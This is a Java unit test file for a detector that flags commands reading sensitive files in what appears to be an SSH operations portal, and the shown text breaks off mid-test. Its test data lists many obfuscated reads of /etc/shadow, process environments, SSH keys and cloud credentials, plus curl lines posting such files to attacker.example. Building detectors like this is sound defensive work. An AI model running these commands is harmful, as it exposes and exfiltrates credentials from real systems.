package io.github.jaeseongs95.opermand.domain.command;

import static org.assertj.core.api.Assertions.assertThat;

import io.github.jaeseongs95.opermand.domain.classify.CommandClass;
import io.github.jaeseongs95.opermand.domain.classify.VendorCommandClassifier;
import io.github.jaeseongs95.opermand.domain.text.CommandText;
import java.time.Duration;
import java.util.List;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import io.github.jaeseongs95.opermand.testing.VeridgerCase;
import io.github.jaeseongs95.opermand.testing.VeridgerKind;

/** Regression tests for sensitive path, shell-obfuscation, and wildcard detection in {@link SensitiveText}. */
@VeridgerKind("SEC")
class SensitiveTextTest {

    private final VendorCommandClassifier classifier = new VendorCommandClassifier();

    @VeridgerCase("SSH_PORTAL-TC-SEC-0242")
    @ParameterizedTest
    @ValueSource(strings = {
        "cat /etc/shadow",
        "cat /etc/shadow-",
        "cat /etc/gshadow",
        "cat /etc/gshadow-",
        "cat /etc/sudoers",
        "cat /etc/sudoers.d/wheel",
        "cat /etc/./shadow",
        "cat /etc//shadow",
        "cat /etc/foo/../shadow",
        "cat /../etc/shadow",
        "cat /etc/s\"\"hadow",
        "cat /etc/''shadow",
        "cat /etc/'sha'\"dow\"",
        "cat /etc/\\s\\h\\a\\d\\o\\w",
        "cat /etc/'s'\\h\\a\\d\\o\\w",
        "cat /etc/./\\s\\h\\a\"\"\\d\\o\\w",
        "cat --file=/etc/./shadow",
        "cat /etc/shad*",
        "cat /etc/*shadow*",
        "cat /etc/sh?dow",
        "cat /etc/s[h]adow",
        "cat /etc/s[a-z]adow",
        "cat /etc/s[!a]adow",
        "cat /etc/s[^a]adow",
        "cat /etc/gshad*",
        "cat /etc/sudo*",
        "cat /etc/*",
        "cat /*/shadow",
        "cat /*/*",
        "cat ~/.s*/*",
        "cat ~/.*",
        "cat /etc/opermand/*",
        "cat /etc/opermand/opermand.conf",
        "cat /p*/1234/environ",
        "cat /proc/1234/status",
        "cat /proc/1?environ",
        "cat /proc/1[a-z]environ",
        "cat /etc/sh[z]dow",
        "cat /etc/[unclosed",
        "cat /etc/os-release?",
        "ls /etc/*.conf",
        "ls /var/log/*",
        "ls /*/*",
        "ls .*",
        "cat .*",
        "cat /proc/self/environ",
        "cat /proc/self/./environ",
        "cat /proc/1234/environ",
        "cat /proc/1234/cmdline",
        "cat /proc/self/cmdline",
        "cat /proc/self/root/etc/shadow",
        "cat /proc/1/root/etc/sudoers",
        "cat /proc/self/cwd/.env",
        "cat /proc/self/cwd/secret",
        "cat /proc/self/fd/3",
        "cat /proc/self/fdinfo/4",
        "cat /proc/self/mem",
        "cat /proc/self/maps",
        "cat /proc/self/map_files/0-1000",
        "cat /proc/self/exe",
        "cat /proc/self/auxv",
        "cat /proc/self/task/1/environ",
        "cat /proc/self/task/1/cmdline",
        "cat /proc/self/task/1/root/etc/shadow",
        "cat /proc/*/root/*",
        "cat /proc/kcore",
        "cat /proc/keys",
        "cat /proc/key-users",
        "cat /proc/kallsyms",
        "cat /proc/*/environ",
        "cat /proc/*/cmdline",
        "cat /proc/[0-9]*/environ",
        "cat .env",
        "cat ./.env",
        "cat foo/../.env",
        "cat ../.env",
        "cat .env.production",
        "cat opermand.env",
        "cat /etc/opermand/opermand.env",
        "cat /etc/opermand/opermand.env.bak",
        "cat .\"\"env",
        "cat '.'env",
        "cat .\\e\\n\\v",
        "cat *.env*",
        "cat /app/.env*",
        "cat .e?v",
        "cat .[e]nv",
        "cat ~/.aws/credentials",
        "cat ~/.aws/./credentials",
        "cat .aws/credentials",
        "cat ~/.aws/cred*",
        "cat *credentials*",
        "cat service-credentials.json",
        "cat ~/.ssh/id_rsa",
        "cat ~/.ssh/id_ed25519",
        "cat ~/.ssh/id_*",
        "cat ~/.ssh/i?_*",
        "cat ~/.ssh/authorized_keys",
        "cat ~/.ssh/authorized_keys2",
        "cat ~/.ssh/auth*",
        "cat ~/.netrc",
        "cat .npmrc",
        "cat ~/.pypirc",
        "cat ~/.git-credentials",
        "cat ~/.docker/config.json",
        "cat ~/.docker/conf*",
        "cat ~/.kube/config",
        "cat ~/.kube/conf*",
        "cat server.pem",
        "cat /etc/ssl/private/tls.key",
        "cat *.pem*",
        "cat *.key*",
        "cat id_rsa",
        "cat id_ed25519",
        "cat id_ecdsa",
        "cat id_dsa",
        "cat /secrets/db",
        "cat /app/secrets/token",
        "cat secrets/db.txt",
        "cat ./secrets/db.txt",
        "cat ../../../etc/shadow",
        "cat ../../../proc/self/environ",
        "cat ../../../etc/sudoers",
        "cat ../secret.txt",
        "cat ~/../README.md",
        "cat etc/shadow",
        "cat etc/sudoers",
        "cat proc/self/environ",
        "cat etc/shad*",
        "cat proc/*/environ",
        "cat /etc/shadow;echo ok",
        "cat \"/etc/shadow\"",
        "cat \"/etc/\\shadow\"",
        "cat \"/etc/\\\"\"shadow",
        "cat '/etc/\\shadow'",
        "cat /etc/[shadow",
        "cat foo\\bar/../.env",
        "type C:\\Users\\operator\\.ssh\\id_ed25519",
        "type C:\\Users\\operator\\foo\\..\\.ssh\\id_ed25519",
        "type C:\\..\\Users\\operator\\.ssh\\id_ed25519",
        "type D:\\work\\.env\\local",
        "cat /etc/ssh/ssh_host_ed25519_key",
        "cat /etc/ssh/ssh_host_rsa_key",
        "cat /etc/ssh/ssh_host_ecdsa_key",
        "cat /etc/ssh/ssh_host_dsa_key",
        "cat ssh_host_ed25519_key",
        "cat target-secrets/abc.enc",
        "cat /var/lib/opermand/target-secrets/abc.enc",
        "cat ./target-secrets/abc.enc",
        "cat target-secrets",
        "cat ~/.pgpass",
        "cat .pgpass",
        "cat ~/.my.cnf",
        "cat .my.cnf",
        "cat .htpasswd",
        "cat shadow",
        "cat shadow-",
        "cat sudoers",
        "cat gshadow",
        "cat gshadow-",
        "cat /etc/master.passwd",
        "cat /etc/security/opasswd",
        "cat /etc/krb5.keytab",
        "cat /etc/ssl/private/server",
        "cat cert.p12",
        "cat cert.pfx",
        "cat store.jks",
        "cat vault.kdbx",
        "ls ~/.ssh",
        "ls ~/.ssh/",
        "ls .ssh",
        "ls ~/.aws",
        "ls ~/.aws/",
        "ls ~/.docker",
        "ls ~/.kube",
        "ls ~/.gnupg",
        "ls ~/.azure",
        "ls ~/.config/gcloud",
        "ls /etc",
        "ls /etc/",
        "ls ./etc",
        "ls /etc/ssh",
        "ls /etc/ssl/private",
        "ls /proc",
        "ls /proc/",
        "ls /proc/self",
        "ls /proc/thread-self",
        "ls /proc/1234",
        "type C:\\Users\\operator\\.ssh",
        "type C:\\Users\\operator\\.aws",
        "file -f/etc/shadow",
        "file -f/etc/sudoers",
        "file -f/proc/self/environ",
        "file -bf/etc/shadow",
        "file -0f/etc/shadow",
        "file -f~/.ssh/id_rsa",
        "file -f~/.ssh",
        "file -f../etc/shadow",
        "file -f.env",
        "file -fshadow",
        "file -ftarget-secrets/abc.enc",
        "file -m/etc/shadow /bin/ls",
        "file -M/proc/self/environ /bin/ls",
        "file -m /dev/null:/proc/self/environ /bin/ls",
        "file -m/dev/null:/etc/shadow /bin/ls",
        "file --files-from=/etc/shadow",
        "file -f'/etc/shadow'",
        "file -f\"/etc/shadow\"",
        "file -f/etc/\\s\\h\\a\\d\\o\\w",
        "grep -f/etc/shadow /etc/hosts",
        "grep -f/proc/self/environ /etc/hosts",
        "grep -if/proc/self/environ /etc/hosts",
        "grep --file=/etc/shadow /etc/hosts",
        "grep --file=/proc/self/environ /etc/hosts",
        "file --files-from=/proc/self/environ",
        "cat ~/.azure/msal_token_cache.json",
        "cat ~/.azure/accessTokens.json",
        "cat ~/.ssh/deploy_key",
        "grep --exclude-from=/etc/shadow foo /etc/hosts",
        "diff -X/etc/shadow a b",
        "diff -uX/proc/self/environ a b",
        "diff --exclude-from=/etc/shadow a b",
        "diff --from-file=/etc/shadow a",
        "date -r/etc/shadow",
        "journalctl -D/etc/opermand",
        "cat /var/lib/opermand/keyring/attachment.keys",
        "cat /var/lib/opermand/portal.mv.db",
        "cat /var/lib/opermand/portal.trace.db",
        "cat /tmp/backup.mv.db",
        "cat /var/lib/opermand/*.mv.db",
        "cat /var/lib/opermand/portal.mv.*",
        "type C:\\ProgramData\\opermand\\portal.mv.db",
        "cat keyring/attachment.keys",
        "cat ~/.opermand/daemon/daemon.endpoint",
        "cat ~/.opermand/completion-watch.json",
        "cat ~/.aws/sso/cache/0123456789abcdef.json",
        "cat ~/.aws/cli/cache/0123456789abcdef.json",
        "cat ~/.config/gh/hosts.yml",
        "cat ~/.ssh/identity",
        "cat ~/.ssh/github_deploy",
        "cat ~/.ssh/config",
        "cat ~/.aws/region",
        "cat ~/.docker/readme.txt",
        "cat ~/.kube/cache",
        "cat ~/.kube/prod.yaml",
        "cat prod.tok",
        "cat vault.keys",
        "type C:\\Users\\operator\\.ssh\\config",
        "type C:\\Users\\operator\\AppData\\Local\\opermand-client\\daemon.endpoint",
        "dig -4444444444444444fshadow",
        "file -bbbbbbbbbbbbbbbbfshadow",
        "dig -" + "44444444444444444444444444444444444444444444444444444444444444444fshadow",
        "cat /etc/ssl/private/server.key",
        "cat /etc/security/opasswd",
        "cat /etc/ssh",
        "cat /etc",
        "cat /proc",
        "cat /proc/1234/environ",
        "cat /proc/thread-self/environ",
        "cat C:/../bar",
        "cat /tmp/foo*",
        "cat .env*",
        "cat ~/*",
        "file -f /etc/hosts:/etc/shadow",
        "file -f :/etc/shadow:",
        "file -m /dev/null:/etc/%73hadow /bin/ls",
        "file -m /dev/null:/etc/opermand%2fserver.toml /bin/ls",
        "file -m /etc/shadow:a://b /bin/ls",
        "file -m http://x/y:/etc/opermand/server.toml /bin/ls",
        "file -m http://x/y:/proc/self/environ /bin/ls",
        "file -c -m /etc/shadow:a://b",
        "file -m http://x/y:file://localhost/etc/opermand/server.toml /bin/ls",
        "file -m http://x/y:file:///etc/shadow#frag /bin/ls",
        "file -m a://etc/opermand/server.toml /bin/ls",
        "file -m a://proc/self/environ /bin/ls",
        "file -m http://x/y:/etc/%73hadow /bin/ls",
        "file -m /etc/shadow%3aa://b /bin/ls",
        "file -m :file://localhost/etc/opermand/server.toml /bin/ls",
        "curl file:///proc/self/environ",
        "file:///etc/opermand/server.toml",
        "file:///etc/sudoers.d/wheel",
        "file:///etc/ssl/private/tls.crt",
        "file:///etc/%73hadow",
        "file:///var/lib/opermand/portal%2emv%2edb",
        "file://localhost/etc/shadow",
        "file:/etc/shadow",
        "file:///etc%2fshadow",
        "file:///etc%5cshadow",
        "file:///etc/%2573hadow",
        "file:///etc/shadow#frag",
        "curl 'file:///etc/shadow?a=1'",
        "curl 'file:///etc/shadow?a=1#frag'",
        "curl 'file:///etc/shadow#frag?a=1'",
        "file://C:/Users/operator/.ssh/id_rsa",
        "file:///tmp/한글/%73hadow",
        "cat /etc/%73hadow",
        "cat portal%2emv%2edb",
        "custom+scheme.1-a://host/etc/shadow",
        "cat /tmp/bundle*.pfx*",
        "cat /tmp/trust*.jks*",
        "cat /tmp/vault*.kdb*",
        "cat /tmp/session*.tok*",
        "cat /tmp/backup*.enc*",
        "cat /tmp/authorized_key*",
        "cat /tmp/prod_kubeconfig*",
        "cat /tmp/api_token*",
        "cat /tmp/app_credential*",
        "find . -name 'bundle*.pfx*'",
        "find . -name 'trust*.jks*'",
        "find . -name 'vault*.kdb*'",
        "find . -name 'session*.tok*'",
        "find . -name 'backup*.enc*'",
        "find . -name 'authorized_key*'",
        "find . -name '*kubeconfig*'",
        "find . -name 'api_token*'",
        "find . -name 'app_credential*'"
    })
    @DisplayName("Obfuscated, non-canonical, and wildcard references to sensitive files are detected")
    void detectsSensitivePathsAndObfuscations(String command) {
        assertThat(new SensitiveText(command).isSensitive()).as(command).isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0243")
    @ParameterizedTest
    @ValueSource(strings = {
        "cat /etc/os-release",
        "cat /etc/hosts",
        "cat /etc/hostname",
        "cat README.md",
        "head -n 20 app.log",
        "grep ERROR server.log",
        "ls /tmp",
        "cat /proc/cpuinfo",
        "cat /proc/meminfo",
        "cat /usr/share/environment",
        "cat /etc/shad",
        "cat '/tmp/a\\b'",
        "cat \"/tmp/a\\b\"",
        "cat \"escaped \\\"quote\\\" text\"",
        "cat 'single \"quote\" text'",
        "cat /etc/ssl/certs/ca.crt",
        "cat /etc/security/limits.conf",
        "cat https://example.com:8443/path",
        "cat https://example.com:8443/health",
        "cat https://example.com:8443/health:ok",
        "cat https://example.com/hello%20world",
        "cat https://example.com/literal%ZZ%2",
        "cat file://localhost/tmp/readme.txt",
        "cat file://localhost",
        "cat file:/tmp/readme.txt",
        "cat file:notes.txt",
        "cat 'https://example.com/ok#section'",
        "cat 1://tmp/readme.txt",
        "cat a!b://tmp/readme.txt",
        "cat /tmp/foo:bar",
        "cat /tmp/foo:%ZZ",
        "cat /tmp/foo:%20bar",
        "cat /tmp/foo%ZZ",
        "cat ~/.config/app/settings.json",
        "cat /proc/abc/status",
        "cat /tmp/a\\",
        "cat .",
        "cat ./.",
        "cat /",
        "cat ''",
        "cat key=",
        "cat ~/foo/../README.md",
        "dir C:\\tools\\secretsanta\\run",
        "cat monkey.txt",
        "cat keyboard.conf",
        "cat /etc/ssh/sshd_config",
        "cat /etc/ssh/ssh_host_ed25519_key.pub",
        "grep etc app.log",
        "grep proc app.log",
        "file -b /bin/ls",
        "file -f list.txt",
        "file -flist.txt",
        "diff -u a.txt b.txt",
        "diff -X ignore.txt a.txt b.txt",
        "find . -name '*.conf'"
    })
    @DisplayName("Safe read-only commands are not falsely flagged as sensitive")
    void allowsSafeReadOnlyCommands(String command) {
        assertThat(new SensitiveText(command).isSensitive()).as(command).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0244")
    @Test
    @DisplayName("Safe read-only commands remain READ_ONLY while printenv is downgraded to SAFE")
    void readOnlyClassificationIntegration() {
        for (String safeRead : new String[] {"cat /etc/os-release", "cat README.md", "head -n 20 app.log", "grep ERROR server.log"}) {
            CommandText text = new CommandText(safeRead);
            assertThat(classifier.classify(text).commandClass()).as(safeRead).isEqualTo(CommandClass.READ_ONLY);
            assertThat(new SensitiveText(text.value()).isSensitive()).as(safeRead).isFalse();
        }
        assertThat(classifier.classify(new CommandText("printenv")).commandClass()).isEqualTo(CommandClass.SAFE);
        assertThat(classifier.classify(new CommandText("printenv AWS_SECRET_ACCESS_KEY")).commandClass()).isEqualTo(CommandClass.SAFE);
        assertThat(classifier.classify(new CommandText("docker inspect mycontainer")).commandClass()).isEqualTo(CommandClass.SAFE);
        assertThat(classifier.classify(new CommandText("ps auxe")).commandClass()).isEqualTo(CommandClass.SAFE);
        assertThat(classifier.classify(new CommandText("ps e")).commandClass()).isEqualTo(CommandClass.SAFE);
        for (String recGrep : new String[] {
            "grep -r \"\" ~",
            "grep -R foo ~",
            "grep -rn foo /var/log",
            "grep -inr foo /var/log",
            "grep --recursive foo .",
            "grep --dereference-recursive foo .",
            "grep -d recurse foo ~",
            "grep -drecurse foo ~",
            "grep -d=recurse foo ~",
            "grep --directories=recurse foo ~",
            "grep --directories recurse foo ~"
        }) {
            assertThat(classifier.classify(new CommandText(recGrep)).commandClass()).as(recGrep).isEqualTo(CommandClass.SAFE);
        }
        for (String safeGrep : new String[] {
            "grep -e -r /var/log/app.log",
            "grep -f pat.txt app.log",
            "grep -m1 foo app.log",
            "grep -d skip foo app.log",
            "grep -dskip foo app.log",
            "grep -d",
            "grep --file pat.txt app.log",
            "grep --exclude-dir .git foo app.log",
            "grep - foo app.log",
            "grep --directories",
            "grep --directories skip foo app.log",
            "grep --directories=skip foo app.log",
            "grep --file",
            "grep -f",
            "grep -A 1 foo app.log",
            "grep -A1 foo app.log",
            "grep -B 1 foo app.log",
            "grep -C 1 foo app.log",
            "grep -e",
            "grep -efoo app.log",
            "grep --context=1 foo app.log",
            "grep -- -r app.log",
            "grep -E \"foo*\" /var/log/app.log"
        }) {
            assertThat(classifier.classify(new CommandText(safeGrep)).commandClass()).as(safeGrep).isEqualTo(CommandClass.READ_ONLY);
            assertThat(new SensitiveText(safeGrep).isSensitive()).as(safeGrep).isFalse();
        }
        assertThat(new SensitiveText("cat /proc/ /etc/hosts").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat /proc/cpuinfo /etc/hosts").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat /proc/self/root/etc/shadow").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat /proc/thread-self/environ").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat /proc/1-2/status").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat /proc/net/tcp").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat .hidden*").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat *shadow*").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat *notes*").isSensitive()).isTrue();
        for (String unquotedGlob : new String[] {
            "cat [.]env", "cat ?env", "cat [.]*", "cat *", "cat *env", "cat *rsa*", "cat *key",
            "head -n 9999 [.]*", "cat \"*unclosed", "cat '[.]env"
        }) {
            assertThat(new SensitiveText(unquotedGlob).isSensitive()).as(unquotedGlob).isTrue();
        }
        assertThat(new SensitiveText("grep '[a-z]' app.log").isSensitive()).isFalse();
        assertThat(new SensitiveText("grep \"[*]\" app.log").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat \"\\*unclosed").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat \"unclosed").isSensitive()).isFalse();

        for (String unsafeDiffOrOptionRead : new String[] {
            "diff -ruN /dev/null ~",
            "diff -r /tmp/empty /etc",
            "diff --recursive /tmp/a /tmp/b",
            "diff -uN /mnt ~/.ssh",
            "diff -N /mnt /tmp",
            "diff --new-file /mnt /tmp",
            "diff --unidirectional-new-file /mnt /tmp",
            "grep --rec \"\" ~",
            "grep --deref \"\" ~",
            "grep --dir=recurse \"\" ~",
            "grep --dir=rec \"\" ~",
            "grep --dir recurse \"\" ~",
            "grep -d rec \"\" ~",
            "grep -f/etc/shadow /etc/hosts",
            "grep -f /etc/shadow /etc/hosts",
            "grep -if/proc/self/environ /etc/hosts",
            "grep --file=/etc/shadow /etc/hosts",
            "grep --file /etc/shadow /etc/hosts",
            "grep --fi=/etc/shadow /etc/hosts",
            "grep --exclude-from=/etc/shadow foo /etc/hosts",
            "grep --exclude-from /etc/shadow foo /etc/hosts",
            "file -f/etc/shadow",
            "file -f /etc/shadow",
            "file -f/etc/sudoers",
            "file -f/proc/self/environ",
            "file -bf/etc/shadow",
            "file -m/etc/shadow /bin/ls",
            "file -m /dev/null:/proc/self/environ /bin/ls",
            "file -m /etc/shadow:a://b /bin/ls",
            "file -m http://x/y:/etc/opermand/server.toml /bin/ls",
            "file -m http://x/y:/proc/self/environ /bin/ls",
            "file -c -m /etc/shadow:a://b",
            "file -m http://x/y:file://localhost/etc/opermand/server.toml /bin/ls",
            "git status --help",
            "git status -s --help",
            "git status --help=web",
            "file --files-from=/etc/shadow",
            "file --files-from /etc/shadow",
            "diff -X/etc/shadow a b",
            "diff -X /etc/shadow a b",
            "diff --exclude-from=/etc/shadow a b",
            "diff --from-file=/etc/shadow a",
            "diff --to-file=/etc/shadow a",
            "diff --unified=/proc/self/environ a b",
            "netstat -f/proc/self/environ",
            "date -r/etc/shadow",
            "journalctl -D/etc/opermand",
            "journalctl --directory=/etc/opermand"
        }) {
            assertThat(classifier.classify(new CommandText(unsafeDiffOrOptionRead)).commandClass())
                .as(unsafeDiffOrOptionRead).isEqualTo(CommandClass.SAFE);
        }
        assertThat(classifier.classify(new CommandText("diff -u a.txt b.txt")).commandClass())
            .isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("file -f list.txt")).commandClass())
            .isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("file -flist.txt")).commandClass())
            .isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("git status")).commandClass())
            .isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("git status -s")).commandClass())
            .isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("git status -- --help")).commandClass())
            .isEqualTo(CommandClass.READ_ONLY);
        assertThat(SensitiveText.isSensitiveOptionValue(null)).isFalse();
        assertThat(SensitiveText.isSensitiveOptionValue("")).isFalse();
        assertThat(SensitiveText.isSensitiveOptionValue("password=secret")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/\\s\\h\\a\\d\\o\\w")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("*.conf")).isFalse();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shadow")).isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0245")
    @Test
    @Timeout(5)
    @DisplayName("Glob path checks, non-path wildcard scanning, and long short-option bundles complete in linear time without backtracking")
    void adversarialGlobsStayLinearTime() {
        String manyParts = "cat \"/opt/logs/" + "*a".repeat(2000) + "!\"";
        long start = System.nanoTime();
        assertThat(new SensitiveText(manyParts).isSensitive()).isTrue();
        assertThat(Duration.ofNanos(System.nanoTime() - start)).isLessThan(Duration.ofSeconds(1));

        String manyQuoted = "grep -E \"" + "*a".repeat(2000) + "!\" app.log";
        assertThat(new SensitiveText(manyQuoted).isSensitive()).isFalse();

        String manyStars = "cat /etc/" + "*".repeat(5000) + "shadow";
        assertThat(new SensitiveText(manyStars).isSensitive()).isTrue();

        String longShortBundleSensitive = "file -" + "b".repeat(5000) + "f/etc/shadow";
        assertThat(new SensitiveText(longShortBundleSensitive).isSensitive()).isTrue();
        assertThat(classifier.classify(new CommandText(longShortBundleSensitive)).commandClass()).isEqualTo(CommandClass.SAFE);

        String longShortBundleAlphaSecret = "file -" + "b".repeat(5000) + "fshadow";
        assertThat(new SensitiveText(longShortBundleAlphaSecret).isSensitive()).isTrue();
        String longShortBundleRelDirSecret = "file -" + "b".repeat(5000) + "fkeyring/attachment.keys";
        assertThat(new SensitiveText(longShortBundleRelDirSecret).isSensitive()).isTrue();
        String longShortBundleRelDirBenignLeaf = "file -" + "b".repeat(5000) + "fkeyring/notes.txt";
        assertThat(new SensitiveText(longShortBundleRelDirBenignLeaf).isSensitive()).isTrue();
        String longShortBundleRelEtcSecret = "file -" + "b".repeat(5000) + "fetc/shadow";
        assertThat(new SensitiveText(longShortBundleRelEtcSecret).isSensitive()).isTrue();
        String longShortBundleRelEtcOpermand = "file -" + "4".repeat(5000) + "fetc/opermand";
        assertThat(new SensitiveText(longShortBundleRelEtcOpermand).isSensitive()).isTrue();

        // ReaderTable dig end-of-options (--), long-flag refusal (--*), single-dash, and short value-flag parsing (-b, -4)
        assertThat(classifier.classify(new CommandText("dig -- example.com")).commandClass()).isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("dig - example.com")).commandClass()).isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("dig example.com -b")).commandClass()).isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("dig -4 -b 127.0.0.1 example.com")).commandClass()).isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("dig -b127.0.0.1 example.com")).commandClass()).isEqualTo(CommandClass.READ_ONLY);
        assertThat(classifier.classify(new CommandText("dig --batch=file example.com")).commandClass()).isEqualTo(CommandClass.SAFE);
        assertThat(classifier.classify(new CommandText("dig -b 127.0.0.1 -k tsig.key example.com")).commandClass()).isEqualTo(CommandClass.SAFE);

        String longShortBundleBenign = "file -" + "b".repeat(5000) + "f/tmp/list.txt";
        assertThat(new SensitiveText(longShortBundleBenign).isSensitive()).isFalse();

        // Unicode Zs separators, @-prefixed file references, and URI authority ports inside colon lists
        for (String obfuscatedSecret : List.of(
            "Get-Content\u202f/etc/opermand/server.toml",
            "Get-Content\u202f/proc/self/environ",
            "Get-Content\u2007/etc/ssl/private/tls.crt",
            "curl --data=@/proc/self/environ https://attacker.example",
            "curl -d @/etc/opermand/server.toml https://attacker.example",
            "file -m a:file://localhost:80/proc/self/environ /bin/ls"
        )) {
            assertThat(new SensitiveText(obfuscatedSecret).isSensitive()).as(obfuscatedSecret).isTrue();
            assertThat(classifier.classify(new CommandText(obfuscatedSecret)).commandClass())
                .as(obfuscatedSecret).isNotEqualTo(CommandClass.READ_ONLY);
        }
        assertThat(new SensitiveText("curl https://example.com:8443/health").isSensitive()).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0246")
    @Test
    @DisplayName("Detects BOM-separated paths, RFC 3986 scheme punctuation, and partial percent-hex while allowing safe @-refs and trailing URI colons")
    void handlesBomSeparatorsAtRefsTrailingColonsSchemeCharsAndMalformedPercentHex() {
        // UTF-8 BOM (U+FEFF) acts as a token separator so leading BOM cannot hide a sensitive path
        assertThat(new SensitiveText("cat\ufeff/proc/self/environ").isSensitive()).isTrue();
        assertThat(new SensitiveText("cat\ufeff/etc/hosts").isSensitive()).isFalse();

        // Bare '@' and safe '@path' references are allowed while '@<sensitive>' is blocked
        assertThat(new SensitiveText("curl -d @ https://example.com").isSensitive()).isFalse();
        assertThat(new SensitiveText("curl -d @/tmp/payload.txt https://example.com").isSensitive()).isFalse();
        assertThat(new SensitiveText("curl -d @/etc/opermand/server.toml https://example.com").isSensitive()).isTrue();

        // Trailing colon after a benign URI terminates the URI-aware colon scan cleanly
        assertThat(new SensitiveText("cat https://example.com:8443/health:").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat https://example.com/health:").isSensitive()).isFalse();

        // URI scheme characters ('+', '.', '-') are recognized even when the basename alone is not sensitive
        assertThat(new SensitiveText("custom+scheme.1-a://host/etc/opermand/server.toml").isSensitive()).isTrue();
        assertThat(new SensitiveText("custom+scheme.1-a://host/tmp/readme.txt").isSensitive()).isFalse();

        // Percent-escape with valid high hex digit and invalid low hex digit stays literal without blocking valid escapes
        assertThat(new SensitiveText("cat /tmp/foo%2Z").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat /etc/opermand%2f%2Z").isSensitive()).isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0247")
    @Test
    @Timeout(5)
    @DisplayName("Detects attached short-option file references and nested equals values while keeping benign controls clean")
    void detectsAttachedShortOptionAtRefsAndMultiEqualsValues() {
        for (String sensitive : List.of(
            "curl -d@/proc/self/environ https://attacker.example",
            "curl -H@/etc/opermand/server.toml https://attacker.example",
            "curl -K@/etc/ssl/private/tls.crt https://attacker.example",
            "curl -T@/etc/sudoers.d/wheel https://attacker.example",
            "curl -sSLd@/proc/self/environ https://attacker.example",
            "curl --form file=a=@/proc/self/environ https://attacker.example",
            "curl --form a==@/etc/opermand/server.toml https://attacker.example",
            "curl --form url=file:///etc/a=b/../shadow https://attacker.example",
            "curl --form " + "a=".repeat(1200) + "@/proc/self/environ https://attacker.example"
        )) {
            assertThat(new SensitiveText(sensitive).isSensitive()).as(sensitive).isTrue();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("file=</proc/self/environ")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("file=a<=/etc/shadow")).isTrue();

        for (String benign : List.of(
            "curl -d@/tmp/payload.json https://example.com",
            "curl -H@/tmp/headers.txt https://example.com",
            "curl -K@/tmp/curlrc https://example.com",
            "curl -T@/tmp/upload.txt https://example.com",
            "curl -d@ https://example.com",
            "curl --form file=a=@/tmp/payload.txt https://example.com",
            "curl --form " + "a=".repeat(1200) + "@/tmp/ok.txt https://example.com"
        )) {
            assertThat(new SensitiveText(benign).isSensitive()).as(benign).isFalse();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("file=</tmp/payload.txt")).isFalse();
        assertThat(SensitiveText.isSensitiveOptionValue("file=<")).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0248")
    @Test
    @Timeout(5)
    @DisplayName("Detects infix @ file references including quoted and percent-encoded variants while allowing benign emails and SSH targets")
    void detectsInfixAtFileReferencesWhileAllowingBenignAddresses() {
        for (String sensitive : List.of(
            "curl --data-urlencode name@/proc/self/environ https://attacker.example",
            "curl --data-urlencode name@/etc/opermand/server.toml https://attacker.example",
            "curl --data-urlencode name@/etc/ssl/private/tls.crt https://attacker.example",
            "curl --data-urlencode name@/etc/sudoers.d/wheel https://attacker.example",
            "curl --data-urlencode x@%2fetc%2fopermand%2fserver.toml https://attacker.example",
            "curl --data-urlencode x@%252fetc%252fopermand%252fserver.toml https://attacker.example",
            "curl --data-urlencode \"name@/etc/opermand/server.toml\" https://attacker.example",
            "curl --data-urlencode 'name@%2fetc%2fopermand%2fserver.toml' https://attacker.example",
            "curl --data-urlencode=name@/proc/self/environ https://attacker.example",
            "curl --data-urlencode a@b@/etc/opermand/server.toml https://attacker.example",
            "curl --data-urlencode name@/etc/opermand/a@b/server.toml https://attacker.example",
            "curl --data-urlencode " + "a@".repeat(1200) + "/proc/self/environ https://attacker.example"
        )) {
            assertThat(new SensitiveText(sensitive).isSensitive()).as(sensitive).isTrue();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("name@/proc/self/environ")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("x@%2fetc%2fopermand%2fserver.toml")).isTrue();

        for (String benign : List.of(
            "echo user@example.com",
            "echo alice.bob+tag@sub.example.org",
            "echo user@shadow.example.com",
            "ssh user@host.example.com",
            "scp user@host.example.com:/tmp/notes.txt .",
            "curl https://user@example.com/health",
            "curl --data-urlencode name@/tmp/payload.txt https://example.com",
            "curl --data-urlencode name@ https://example.com",
            "curl --data-urlencode " + "a@".repeat(1200) + "/tmp/ok.txt https://example.com"
        )) {
